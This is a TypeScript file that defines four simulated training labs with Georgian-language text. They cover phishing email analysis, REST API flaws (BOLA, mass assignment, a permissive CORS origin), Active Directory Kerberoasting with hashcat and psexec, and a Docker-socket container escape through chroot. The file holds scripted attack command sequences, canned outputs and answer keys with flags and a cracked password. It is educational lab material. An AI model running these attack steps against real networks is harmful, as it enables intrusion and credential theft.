import type { Lab } from "./types";

export const labPhishHook: Lab = {
  id: "phish-hook",
  title: "Phish Hook",
  difficulty: "საშუალო",
  kind: "Blue Team · Phishing · OSINT",
  ip: "mail://incident-2026-1123",
  story:
    "თანამშრომელმა შეატყობინა წერილზე, რომელიც ბანკის IT-გუნდის სახელით მოვიდა. შენ SOC-ში ხარ: გააანალიზე წერილი, დომენები და ბმული, შემდეგ კი სწორად შეატყობინე ინციდენტზე.",
  startCtx: "local",
  prompts: {
    local: "analyst@soc:~$",
  },
  intro:
    "გაქვს ფაილები: message.eml, payload.b64\nბრძანებები: mail, cat, dig, whois, curl, base64 -d, report\nჩაწერე `help` ან `hint`.",
  helpText:
    "სასარგებლო ნაბიჯები:\n  mail                         — შემოსული წერილების სია\n  mail 1 / cat message.eml     — წერილის სათაურები და შიგთავსი\n  dig TXT qartu-bank.ge        — SPF/DMARC ჩანაწერები\n  whois login-verify.net       — დომენის ინფორმაცია\n  curl -I https://...          — მხოლოდ HTTP სათაურები\n  base64 -d payload.b64        — დაკოდირებული ბმული\n  report security@qartu-bank.ge — ინციდენტის რეპორტი",
  tasks: [
    {
      id: "from",
      q: "რომელი დომენიდან მოვიდა წერილი (From)?",
      answer: ["helpdesk-qartu.net"],
      hint: "mail 1 ან cat message.eml",
      xp: 10,
    },
    {
      id: "host",
      q: "რომელი მასპინძლის სახელია ბმულის ნამდვილი მიმართულება?",
      answer: ["login.qartu-secure.net"],
      hint: "ბმულში ნახე ორი წერტილი: qartu-bank.ge მხოლოდ სახელშია, მასპინძელი ბოლოს არის.",
      xp: 15,
    },
    {
      id: "spf",
      q: "რომელი ავთენტიფიკაციის შედეგი ჩანს წერილში? (მაგ. spf=fail)",
      answer: ["spf=softfail", "spf=fail", "softfail", "fail"],
      hint: "წერილის Received-SPF ველი",
      xp: 15,
    },
    {
      id: "b64",
      q: "რა მისამართი იშიფრება payload.b64-ში?",
      answer: ["https://login.qartu-secure.net/reset", "login.qartu-secure.net/reset"],
      hint: "base64 -d payload.b64",
      xp: 15,
    },
    {
      id: "source",
      q: "ყალბი გვერდის HTML კომენტარში დამალული flag?",
      answer: ["geo{phishing_link_analyzed}"],
      hint: "curl https://login.qartu-secure.net/reset",
      xp: 25,
    },
    {
      id: "report",
      q: "რომელ მისამართზე უნდა გაიგზავნოს თანამშრომელმა რეპორტი?",
      answer: ["security@qartu-bank.ge"],
      hint: "report security@qartu-bank.ge",
      xp: 20,
    },
  ],
  rules: [
    {
      re: /^mail\s+1$/,
      out: `From: "Qartu Bank IT" <helpdesk@helpdesk-qartu.net>
Reply-To: support@helpdesk-qartu.net
To: undisclosed-recipients:;
Subject: თქვენი პაროლის ვადა იწურება — დაუყოვნებლივ განაახლეთ
Date: Mon, 23 Nov 2026 09:42:11 +0400
Received-SPF: softfail (qartu-bank.ge: domain does not designate sender)
Authentication-Results: mx.qartu-bank.ge; dkim=none; dmarc=none

ძვირფასო მომხმარებელო,
უსაფრთხოების განახლების გამო პაროლი 24 საათში იწურება.
განაახლეთ აქ: https://qartu-bank.ge.login.qartu-secure.net/reset
— IT გუნდი`,
    },
    {
      re: /^cat\s+message\.eml$/,
      out: `Received-SPF: softfail
Authentication-Results: dkim=none; dmarc=none
From: "Qartu Bank IT" <helpdesk@helpdesk-qartu.net>
Reply-To: support@helpdesk-qartu.net
Subject: თქვენი პაროლის ვადა იწურება — დაუყოვნებლივ განაახლეთ
Link: https://qartu-bank.ge.login.qartu-secure.net/reset`,
    },
    {
      re: /^mail$/,
      out: `1  “Qartu Bank IT”  პაროლის ვადა იწურება  09:42  (საეჭვო)
2  “Dev Team”       ყოველკვირეული ანგარიში    08:10
3  “Qartu Bank”     ახალი პირობები            გუშინ`,
    },
    {
      re: /^dig\s+TXT\s+helpdesk-qartu\.net$/,
      out: `; <<>> DiG 9.18 <<>> TXT helpdesk-qartu.net
;; ->>HEADER<<- opcode: QUERY, status: NXDOMAIN
;; TXT  helpdesk-qartu.net  — ჩანაწერი არ არსებობს
(გამგზავნი დომენს SPF-ის ჩანაწერიც კი არ აქვს.)`,
    },
    {
      re: /^dig\s+TXT\s+qartu-bank\.ge$/,
      out: `; <<>> DiG 9.18 <<>> TXT qartu-bank.ge
qartu-bank.ge.          3600  IN  TXT  "v=spf1 include:_spf.qartu-bank.ge -all"
qartu-bank.ge.          3600  IN  TXT  "v=DMARC1; p=reject; rua=mailto:dmarc@qartu-bank.ge"
(ნამდვილ დომენს მკაცრი DMARC აქვს — გამგზავნის დომენს კი არა.)`,
    },
    {
      re: /^whois\s+login-verify\.net$/,
      out: `Domain Name: LOGIN-VERIFY.NET
Created: 2026-11-19 (4 დღის წინ)
Registrar: (დამალულია)
Name Server: ns1.cheap-hosting.example
(ახალი დომენი + „login“ სახელში = კლასიკური ფიშინგ-ინფრასტრუქტურა.)`,
    },
    {
      re: /^whois\s+helpdesk-qartu\.net$/,
      out: `Domain Name: HELPDESK-QARTU.NET
Created: 2026-11-20
Registrant: Redacted
(დომენი ნამდვილ qartu-bank.ge-ს არ ეკუთვნის.)`,
    },
    { re: /^base64\s+(-d|--decode)\s+payload\.b64$/, out: "https://login.qartu-secure.net/reset" },
    { re: /^cat\s+payload\.b64$/, out: "aHR0cHM6Ly9sb2dpbi5xYXJ0dS1zZWN1cmUubmV0L3Jlc2V0" },
    {
      re: /^curl\s+-I\b.*login\.qartu-secure\.net/,
      out: `HTTP/1.1 200 OK
Server: nginx/1.18.0
Set-Cookie: phish_session=1a2b3c; Path=/
Content-Type: text/html
(გვერდი ცოცხალია — მაგრამ ბრაუზერში არ გახსნა, მხოლოდ სათაურები.)`,
    },
    {
      re: /^curl\b.*login\.qartu-secure\.net\/reset/,
      out: `<!DOCTYPE html>
<html><head><title>Qartu Bank — პაროლის აღდგენა</title></head>
<body>
<h1>შეიყვანეთ ახალი პაროლი</h1>
<form action="/collect" method="POST">
  <input name="email"><input name="password" type="password">
</form>
<!-- incident proof: GEO{phishing_link_analyzed} -->
</body></html>`,
    },
    {
      re: /^curl\b.*qartu-bank\.ge/,
      out: `<!DOCTYPE html>
<html><head><title>Qartu Bank</title></head>
<body><h1>ნამდვილი საიტი</h1><p>აქ არის მხოლოდ სასწავლო სიმულაცია.</p></body></html>`,
    },
    {
      re: /^report\s+security@qartu-bank\.ge$/,
      out: `რეპორტი მიღებულია:
  თემა: საეჭვო წერილი — From: helpdesk@helpdesk-qartu.net
  მიმაგრებულია: message.eml (სათაურებით)
  ბმული: login.qartu-secure.net
  რეკომენდაცია: დომენის ბლოკი, მომხმარებლების გაფრთხილება.
სწორად შეატყობინეთ — არ დაგიწკაპუნებიათ ბმულზე.`,
      set: ["reported"],
    },
    { re: /^report\b/, out: "გამოიყენე: report security@qartu-bank.ge" },
    { re: /^whoami$/, out: "analyst" },
  ],
};

export const labApiVault: Lab = {
  id: "api-vault",
  title: "API Vault",
  difficulty: "საშუალო",
  kind: "Web · REST API · BOLA · Mass Assignment",
  ip: "10.10.11.91",
  story:
    "ტრენინგული ფინტექ-სერვისის API გაიხსნა ტესტირებისთვის. დოკუმენტაცია ღიაა, ავთენტიფიკაცია — დემო ტოკენით. იპოვე, რა ხდება მაშინ, როცა მოთხოვნას სხვა მომხმარებლისთვის აგზავნი.",
  startCtx: "local",
  prompts: { local: "kali@kali:~$" },
  intro:
    "სამიზნე: http://10.10.11.91\nდემო ტოკენი: Bearer demo.user.token\nჩაწერე `help` ან `hint`.",
  helpText:
    'სცადე:\n  curl http://10.10.11.91/openapi.json\n  curl -H "Authorization: Bearer demo.user.token" http://10.10.11.91/api/users/1001\n  შეცვალე 1001 → 1002\n  curl -X PATCH ... -H "Content-Type: application/json" -d \'{"role":"admin"}\'\n  curl -X OPTIONS http://10.10.11.91/api/users/1001',
  tasks: [
    {
      id: "docs",
      q: "რომელი გზა აბრუნებს API-ის დოკუმენტაციას?",
      answer: ["/openapi.json", "openapi.json"],
      hint: "curl http://10.10.11.91/openapi.json",
      xp: 10,
    },
    {
      id: "bola",
      q: "სხვა მომხმარებლის მონაცემის წაკითხვისას მიღებული flag?",
      answer: ["geo{bola_exposes_everyone}"],
      hint: "შეცვალე ID: /api/users/1002",
      xp: 20,
    },
    {
      id: "mass",
      q: "რომელი ველის გაგზავნით მიიღე ადმინის როლი?",
      answer: ["role", '"role"', "role=admin"],
      hint: 'PATCH მოთხოვნაში გააგზავნე {"role":"admin"}',
      xp: 20,
    },
    {
      id: "cors",
      q: "რომელი header-ის არასწორი კონფიგურაცია აძლევს სხვა საიტს მონაცემის წაკითხვას?",
      answer: [
        "access-control-allow-origin",
        "access-control-allow-origin: https://evil.test",
        "cors",
      ],
      hint: "გააგზავნე Origin: https://evil.test",
      xp: 15,
    },
    {
      id: "methods",
      q: "რომელი მეთოდია დამატებით დაშვებული OPTIONS-ის პასუხში?",
      answer: ["delete"],
      hint: "curl -X OPTIONS http://10.10.11.91/api/users/1001",
      xp: 10,
    },
    {
      id: "final",
      q: "ადმინის ექსპორტიდან მიღებული საბოლოო flag?",
      answer: ["geo{mass_assignment_grants_admin}"],
      hint: "როცა როლი გაქვს: GET /api/admin/export",
      xp: 30,
    },
  ],
  rules: [
    {
      re: /^curl\b.*10\.10\.11\.91\/openapi\.json/,
      out: `{"openapi":"3.0.3","info":{"title":"Vault API","version":"1.2"},"paths":{
  "/api/users/{id}":["get","patch","delete"],
  "/api/admin/export":["get"],
  "/graphql":["post"]
}}`,
      set: ["docs"],
    },
    {
      re: /^curl\b(?=.*-X\s+OPTIONS)(?=.*\/api\/users\/)/,
      out: `HTTP/1.1 204 No Content
Allow: GET, HEAD, PATCH, DELETE, OPTIONS
Access-Control-Allow-Methods: GET, PATCH, DELETE, OPTIONS`,
    },
    {
      re: /^curl\b(?=.*-X\s+PATCH)(?=.*"role"\s*:\s*"admin")(?=.*\/api\/users\/)/,
      out: `HTTP/1.1 200 OK
{"id":1001,"user":"demo","role":"admin","message":"პროფილი განახლდა"}
(სერვერმა მომხმარებელს თავად მიანიჭა ადმინის როლი — Mass Assignment.)`,
      set: ["admin"],
    },
    {
      re: /^curl\b(?=.*-X\s+PATCH)(?=.*\/api\/users\/)/,
      out: `HTTP/1.1 200 OK
{"id":1001,"user":"demo","role":"user"}`,
    },
    {
      re: /^curl\b(?=.*-X\s+DELETE)(?=.*\/api\/users\/1002)/,
      out: "HTTP/1.1 403 Forbidden\n(წაშლისთვის ადმინის როლია საჭირო)",
    },
    { re: /^curl\b(?=.*-X\s+DELETE)(?=.*\/api\/users\/)/, out: "HTTP/1.1 403 Forbidden" },
    {
      re: /^curl\b(?=.*\/api\/admin\/export)(?=.*Bearer\s+demo\.user\.token)/,
      need: ["admin"],
      out: `HTTP/1.1 200 OK
{"export":"GEO{mass_assignment_grants_admin}","records":4821}`,
    },
    {
      re: /^curl\b(?=.*\/api\/admin\/export)/,
      out: 'HTTP/1.1 403 Forbidden\n{"error":"admin role required"}',
    },
    {
      re: /^curl\b(?=.*Origin:\s*https:\/\/evil\.test)(?=.*\/api\/users\/)/,
      out: `HTTP/1.1 200 OK
Access-Control-Allow-Origin: https://evil.test
Access-Control-Allow-Credentials: true
{"user":"demo","role":"user"}
(არასწორი CORS: ნებისმიერ ორიგინს მოემსახურება და credentials-საც უშვებს.)`,
      set: ["cors"],
    },
    {
      re: /^curl\b(?=.*\/api\/users\/1002)(?=.*Bearer\s+demo\.user\.token)/,
      out: `HTTP/1.1 200 OK
{"id":1002,"user":"nino","email":"nino@qartu.test","balance":2450,
 "note":"GEO{bola_exposes_everyone}"}
(სერვერმა არ შეამოწმა, ეკუთვნის თუ არა ეს ობიექტი მოთხოვნის გამგზავნს.)`,
      set: ["bola"],
    },
    {
      re: /^curl\b(?=.*\/api\/users\/1003)(?=.*Bearer\s+demo\.user\.token)/,
      out: `HTTP/1.1 200 OK
{"id":1003,"user":"marko","email":"marko@qartu.test","balance":120}`,
    },
    {
      re: /^curl\b(?=.*\/api\/users\/)(?=.*Bearer\s+demo\.user\.token)/,
      out: `HTTP/1.1 200 OK
{"id":1001,"user":"demo","email":"demo@qartu.test","role":"user"}`,
    },
    {
      re: /^curl\b(?=.*\/graphql)(?=.*__schema)/,
      out: `HTTP/1.1 200 OK
{"data":{"__schema":{"types":[{"name":"Query"},{"name":"User"},{"name":"AdminExport"}]}}}
(Introspection ჩართულია.)`,
    },
    {
      re: /^curl\b(?=.*\/graphql)/,
      out: `HTTP/1.1 400 Bad Request
{"errors":[{"message":"query is required"}]}`,
    },
    {
      re: /^curl\b.*10\.10\.11\.91\/?$/,
      out: `HTTP/1.1 200 OK
{"service":"Vault API","docs":"/openapi.json","health":"/api/health"}`,
    },
    { re: /^curl\b/, out: "HTTP/1.1 404 Not Found" },
  ],
};

export const labAdOutpost: Lab = {
  id: "ad-outpost",
  title: "AD Outpost",
  difficulty: "რთული",
  kind: "Windows · Active Directory · Kerberos",
  ip: "10.10.12.20",
  story:
    "შენ ხარ იზოლირებულ ქსელში, სადაც 10.10.12.20 დომენ-კონტროლერია. გამოიკვლიე ღია სერვისები, გაზიარებული რესურსები და სერვის-ანგარიში, შემდეგ კი მიაღწიე დომენის flag-ს.",
  startCtx: "local",
  prompts: {
    local: "kali@kali:~$",
    ad_shell: "svc_backup@DC01:\\>",
  },
  intro:
    "სამიზნე: 10.10.12.20 (corp.local)\nხელსაწყოები: nmap, smbclient, enum4linux, Get-User, Get-SPN, kerberoast, hashcat, psexec\nჩაწერე `help` ან `hint`.",
  helpText:
    "ნაბიჯები:\n  nmap -sC -sV 10.10.12.20\n  smbclient -L //10.10.12.20\n  smbclient //10.10.12.20/public -N\n  cat notes.txt\n  enum4linux -a 10.10.12.20\n  Get-SPN svc_backup\n  kerberoast svc_backup\n  hashcat -m 13100 tgs.txt rockyou.txt\n  psexec //10.10.12.20 -u svc_backup -p <პაროლი> cmd",
  tasks: [
    {
      id: "dc",
      q: "რომელი როლი აქვს 10.10.12.20-ს? (სამი სიტყვა, ინგლისურად)",
      answer: ["domain controller", "domain controller server"],
      hint: "პორტები 53, 88, 389, 445 — ეს დომენ-კონტროლერის ნიშანია.",
      xp: 10,
    },
    {
      id: "share",
      q: "რომელი გაზიარებული საქაღალდეა ანონიმურად ხელმისაწვდომი?",
      answer: ["public", "//10.10.12.20/public"],
      hint: "smbclient -L //10.10.12.20",
      xp: 10,
    },
    {
      id: "svc",
      q: "რომელი სერვის-ანგარიში ჩანს notes.txt-ში?",
      answer: ["svc_backup"],
      hint: "ჩამოტვირთე notes.txt და წაიკითხე.",
      xp: 15,
    },
    {
      id: "spn",
      q: "რა არის SPN-ის მთავარი დანიშნულება Kerberos-ში?",
      answer: ["სერვისის უნიკალური სახელი", "service principal name", "service principal"],
      hint: "Get-SPN svc_backup",
      xp: 15,
    },
    {
      id: "crack",
      q: "რა არის svc_backup-ის პაროლი?",
      answer: ["backup2019!", "backup2019"],
      hint: "kerberoast → hashcat -m 13100 ... rockyou.txt",
      xp: 25,
    },
    {
      id: "flag",
      q: "დომენის საბოლოო flag?",
      answer: ["geo{kerberoast_opens_the_domain}"],
      hint: "psexec //10.10.12.20 -u svc_backup -p ... cmd, შემდეგ type C:\\flag.txt",
      xp: 35,
    },
  ],
  rules: [
    {
      re: /^nmap\b.*10\.10\.12\.20/,
      out: `Starting Nmap 7.94 at 2026-11-23 21:10 UTC
Nmap scan report for DC01.corp.local (10.10.12.20)
PORT    STATE SERVICE       VERSION
53/tcp  open  domain        ISC BIND
88/tcp  open  kerberos-sec  Microsoft Windows Kerberos
135/tcp open  msrpc         Microsoft Windows RPC
139/tcp open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp open  ldap          Microsoft Windows Active Directory LDAP
445/tcp open  microsoft-ds  Microsoft Windows Server 2019
Service Info: Host: DC01; OS: Windows; Domain: CORP.LOCAL`,
    },
    {
      re: /^smbclient\s+-L\s+\/\/10\.10\.12\.20/,
      out: `Sharename       Type      Comment
---------       ----      -------
public          Disk      "დოკუმენტები ყველასთვის"
IPC$            IPC       Remote IPC
NETLOGON        Disk      Logon server share
SYSVOL          Disk      Logon server share`,
    },
    {
      re: /^smbclient\s+\/\/10\.10\.12\.20\/public/,
      out: `smb: \\> ls
  notes.txt                     A  214  Nov 19 14:02
  README.txt                    A   88  Nov 10 09:11
smb: \\> get notes.txt
getting file notes.txt of size 214 as notes.txt (12.4 KiloBytes/sec)`,
      set: ["got_notes"],
    },
    {
      re: /^cat\s+notes\.txt$/,
      need: ["got_notes"],
      out: `ადმინის შენიშვნა:
სარეზერვო სკრიპტი უშვებს svc_backup-ს. SPN რეგისტრირებულია
MSSQLSvc/DC01.corp.local:1433-ზე. პაროლი ძველი როლის სტილშია —
როგორც ჩანს, wordlist-ით იშიფრება.

P.S. ეს ყველაფერი სასწავლო სიმულაციაა.`,
    },
    {
      re: /^cat\s+notes\.txt$/,
      out: "cat: notes.txt: ფაილი ვერ მოიძებნა — ჯერ ჩამოტვირთე smbclient-ით.",
    },
    {
      re: /^enum4linux\b.*10\.10\.12\.20/,
      out: `============================================
|    Users on 10.10.12.20                   |
============================================
administrator  (RID 500)
guest          (RID 501)
svc_backup     (RID 1104) — Service Principal Name აქვს
============================================
|    Domain: CORP.LOCAL                     |
============================================`,
    },
    {
      re: /^Get-User\s+svc_backup$/i,
      out: `Name        : svc_backup
Enabled     : True
Description : Backup service account
MemberOf    : {Domain Users, Backup Operators}
SPN         : MSSQLSvc/DC01.corp.local:1433`,
    },
    {
      re: /^Get-SPN\s+svc_backup$/i,
      out: `SPN: MSSQLSvc/DC01.corp.local:1433
(SPN არის სერვისის უნიკალური სახელი, რომლითაც Kerberos ბილეთი მოითხოვება.)`,
      set: ["spn"],
    },
    {
      re: /^kerberoast\s+svc_backup$/i,
      need: ["spn"],
      out: `$krb5tgs$23$*svc_backup$CORP.LOCAL$MSSQLSvc/DC01...$*c29mZSBoYXNo...
(ბილეთი შენახულია tgs.txt-ში. ახლა პაროლის გამოცნობა ლოკალურად შეიძლება.)`,
      set: ["tgs"],
    },
    { re: /^kerberoast\b/, out: "ჯერ იპოვე სერვის-ანგარიშის SPN: Get-SPN svc_backup" },
    {
      re: /^hashcat\b.*-m\s*13100.*rockyou.*/,
      need: ["tgs"],
      out: `hashcat (v6.2.6) starting...
$c29mZSBoYXNo...:Backup2019!
Session..........: hashcat
Status...........: Cracked
(სერვის-ანგარიშის პაროლი გამოცნობილია.)`,
      set: ["cracked"],
    },
    {
      re: /^psexec\b.*svc_backup.*Backup2019!/i,
      need: ["cracked"],
      out: `Connecting to 10.10.12.20...
C:\\Windows\\system32>whoami
corp\\svc_backup
(წვდომა მიღებულია.)`,
      goto: "ad_shell",
    },
    {
      re: /^psexec\b.*svc_backup/,
      out: "Authentication failure — პაროლი ჯერ არ არის გამოცნობილი.",
    },
    { re: /^whoami$/i, out: "corp\\svc_backup" },
    { re: /^dir$/i, out: " Volume in drive C has no label\n flag.txt" },
    { re: /^type\s+C:\\flag\.txt$/i, out: "GEO{kerberoast_opens_the_domain}" },
    { re: /^(exit|logout)$/i, out: "Connection closed.", goto: "local" },
  ],
};

export const labContainerEscape: Lab = {
  id: "container-escape",
  title: "Container Escape",
  difficulty: "რთული",
  kind: "Linux · Docker · Misconfiguration",
  ip: "ctr-7f3a",
  story:
    "თქვენ მოხვდით კონტეინერში, რომელიც თითქოს root-ით მუშაობს, მაგრამ სინამდვილეში შეზღუდულია. იპოვე კონფიგურაციის შეცდომა, რომელიც ჰოსტზე გაგიყვანს და აიღე საბოლოო flag.",
  startCtx: "box",
  prompts: {
    box: "root@ctr-7f3a:/#",
    host: "root@docker-host:~#",
  },
  intro:
    "კონტეინერი: ctr-7f3a\nბრძანებები: id, env, ls, mount, curl, docker, chroot, cat\nჩაწერე `help` ან `hint`.",
  helpText:
    "იდეები:\n  id; capsh --print\n  env\n  ls -la /var/run\n  curl --unix-socket /var/run/docker.sock http://localhost/containers/json\n  docker inspect host-mount\n  mount\n  chroot /host sh",
  tasks: [
    {
      id: "caps",
      q: "რომელი ობიექტი აძლევს Docker daemon-თან წვდომას კონტეინერიდან?",
      answer: ["/var/run/docker.sock", "docker.sock", "unix socket"],
      hint: "ls -la /var/run",
      xp: 15,
    },
    {
      id: "container",
      q: "რომელი კონტეინერი აქვს ჰოსტის ფაილური სისტემა მიმაგრებული?",
      answer: ["host-mount"],
      hint: "curl --unix-socket ... /containers/json",
      xp: 15,
    },
    {
      id: "path",
      q: "რომელ გზაზეა ჰოსტის ძირი კონტეინერში მიმაგრებული?",
      answer: ["/host", "/host/"],
      hint: "docker inspect host-mount ან mount",
      xp: 15,
    },
    {
      id: "escape",
      q: "რომელი ბრძანებით „გადავერთეთ“ ჰოსტის გარემოში?",
      answer: ["chroot /host sh", "chroot /host /bin/sh", "chroot /host"],
      hint: "chroot /host sh",
      xp: 25,
    },
    {
      id: "flag",
      q: "ჰოსტის root-ფაილში არსებული flag?",
      answer: ["geo{never_mount_docker_socket}"],
      hint: "cat /root/flag.txt ჰოსტის გარემოში",
      xp: 35,
    },
  ],
  rules: [
    {
      ctx: ["box"],
      re: /^id$/,
      out: "uid=0(root) gid=0(root) groups=0(root)\n(თუმცა კონტეინერში capabilities შეზღუდულია — root აქ არ ნიშნავს ჰოსტის root-ს.)",
    },
    {
      ctx: ["box"],
      re: /^env$/,
      out: `HOSTNAME=ctr-7f3a
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin
DOCKER_HOST=unix:///var/run/docker.sock
HOME=/root`,
    },
    {
      ctx: ["box"],
      re: /^capsh\s+--print$/,
      out: "Current: = cap_chown,cap_dac_override,cap_net_bind_service...\n(scapabilities-ის სრული ნაკრები არ გვაქვს, მაგრამ socket-ი გვაქვს.)",
    },
    {
      ctx: ["box"],
      re: /^ls\s+-la\s+\/var\/run$/,
      out: `total 4
drwxr-xr-x 2 root root   60 Nov 23 20:10 .
srw-rw---- 1 root docker 0 Nov 23 20:10 docker.sock
(სოკეტი ნიშნავს: ვინც მას წვდომა აქვს, მას შეუძლია ახალი კონტეინერის შექმნა.)`,
    },
    {
      ctx: ["box"],
      re: /^curl\b.*--unix-socket\s+\/var\/run\/docker\.sock.*\/containers\/json/,
      out: `[{"Id":"7f3a...","Names":["/ctr-7f3a"],"Image":"alpine:3.19"},
 {"Id":"91bc...","Names":["/host-mount"],"Image":"alpine:3.19",
  "Mounts":[{"Source":"/","Destination":"/host","Mode":"rw"}]}]
(მეორე კონტეინერს ჰოსტის ძირი rw რეჟიმში აქვს მიმაგრებული.)`,
    },
    {
      ctx: ["box"],
      re: /^docker\s+inspect\s+host-mount$/,
      out: `"Mounts": [
  {
    "Type": "bind",
    "Source": "/",
    "Destination": "/host",
    "Mode": "rw",
    "RW": true
  }
]
(კლასიკური შეცდომა: ჰოსტის ძირის ჩაწერადი მიმაგრება.)`,
    },
    {
      ctx: ["box"],
      re: /^mount$/,
      out: `/dev/sda1 on / type ext4 (rw,relatime)
/dev/sda1 on /host type ext4 (rw,relatime)
(ჰოსტის ფაილური სისტემა უკვე ხილვადია /host-ზე.)`,
    },
    { ctx: ["box"], re: /^ls\s+\/host\/root$/, out: "flag.txt  .bashrc  .ssh" },
    {
      ctx: ["box"],
      re: /^cat\s+\/host\/root\/flag\.txt$/,
      out: "GEO{never_mount_docker_socket}\n(ტექნიკურად ეს უკვე ჰოსტის ფაილია, თუმცა ჯერ chroot-იც არ გაგიკეთებიათ.)",
    },
    {
      ctx: ["box"],
      re: /^chroot\s+\/host\s+(sh|\/bin\/sh)$/,
      out: "root@docker-host:~# (გარემო შეიცვალა — ახლა ჰოსტში ხართ.)",
      goto: "host",
    },
    { ctx: ["host"], re: /^whoami$/, out: "root" },
    { ctx: ["host"], re: /^pwd$/, out: "/" },
    { ctx: ["host"], re: /^ls\s+\/root$/, out: "flag.txt  .bashrc" },
    { ctx: ["host"], re: /^cat\s+\/root\/flag\.txt$/, out: "GEO{never_mount_docker_socket}" },
    { ctx: ["host"], re: /^exit$/, out: "exit", goto: "box" },
  ],
};
